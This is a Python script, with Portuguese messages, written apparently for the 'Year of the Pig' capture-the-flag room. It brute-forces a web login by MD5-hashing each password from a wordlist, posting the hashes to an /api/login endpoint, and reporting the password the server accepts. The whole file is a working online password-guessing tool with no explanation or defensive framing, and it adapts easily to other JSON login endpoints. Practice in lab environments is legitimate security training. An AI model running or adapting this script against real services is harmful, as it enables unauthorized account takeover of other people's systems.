#!/usr/bin/env python3
"""Testa candidatos no login MD5 da sala Year of the Pig."""
import argparse
import hashlib
import json
import urllib.request


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("url", help="URL base, por exemplo http://<IP>")
    parser.add_argument("usuario")
    parser.add_argument("lista", help="Arquivo com um candidato por linha")
    args = parser.parse_args()

    with open(args.lista, encoding="utf-8", errors="ignore") as candidates:
        for candidate in candidates:
            password = candidate.rstrip("\r\n")
            if not password:
                continue
            digest = hashlib.md5(password.encode()).hexdigest()
            payload = json.dumps({"username": args.usuario, "password": digest}).encode()
            request = urllib.request.Request(
                args.url.rstrip("/") + "/api/login",
                data=payload,
                headers={"Accept": "application/json", "User-Agent": "Mozilla/5.0"},
            )
            try:
                with urllib.request.urlopen(request, timeout=8) as response:
                    result = json.load(response)
            except (OSError, ValueError) as error:
                print(f"Falha de conexão ou resposta: {error}")
                return 1
            if result.get("Response") == "Success":
                print(f"Senha encontrada: {password}")
                return 0
    print("Nenhum candidato foi aceito.")
    return 1


if __name__ == "__main__":
    raise SystemExit(main())
